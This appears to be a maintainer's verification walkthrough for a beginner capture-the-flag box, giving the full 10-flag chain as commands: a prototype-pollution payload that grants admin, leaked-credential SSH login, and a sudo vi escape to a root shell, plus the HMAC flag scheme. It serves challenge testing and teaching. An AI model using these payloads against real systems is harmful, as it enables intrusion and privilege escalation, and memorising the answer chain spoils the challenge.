# domainzero-beginner-helpdesk — live-platform walkthrough

Verified for real on 2026-12-17: built the box image, provisioned a
real per-team instance through a live `ctf-orchestrator`, and walked
the complete 10-flag chain for real -- including actually exploiting
the prototype-pollution bug over HTTP (not just reading the source)
and the real `vi` GTFOBins privesc to root. All 10 flags matched the
platform's own HMAC derivation exactly. No bugs found;
`tests/test_phase13_domainzero_beginner_helpdesk.py` (docker backend)
passes cleanly, all 3 tests.

## Verified chain

```
# Flags 1-3: plain web recon
curl http://<host>:<web_port>/
curl http://<host>:<web_port>/tickets/1
curl http://<host>:<web_port>/CHANGELOG.md

# Confirm not-yet-polluted baseline
curl http://<host>:<web_port>/api/whoami   # {"isAdmin": false}

# Flag 4: the vulnerable merge endpoint, reachable with a harmless payload
curl -X POST http://<host>:<web_port>/api/profile \
    -H 'Content-Type: application/json' -d '{"theme":{"color":"blue"}}'

# Flag 5: the real prototype-pollution payload -- naive recursive
# for...in merge with no __proto__/constructor/prototype filtering
curl -X POST http://<host>:<web_port>/api/profile \
    -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'
curl http://<host>:<web_port>/api/whoami
# -> isAdmin now true on every fresh {} the app creates process-wide

# Flag 6: the now-unlocked admin endpoint, leaking a second credential
curl http://<host>:<web_port>/api/admin/users

# Flag 7: SSH foothold via that leaked credential
ssh <leaked_user>@<host> -p <ssh_port>
cat user.txt

# Flag 8: a hint pointing at sudo/GTFOBins
cat notes.txt
sudo -l   # -> (ALL) NOPASSWD: /usr/bin/vi

# Flag 9: root-only file via the vi GTFOBins escape
sudo vi /var/log/helpdesk-admin.log
# inside vi: :!cat /var/log/helpdesk-admin.log

# Flag 10: full root shell via the same escape
sudo vi -c ':!/bin/bash' /dev/null
# or from inside vi: :!cat /root/root.txt
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-beginner-helpdesk:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
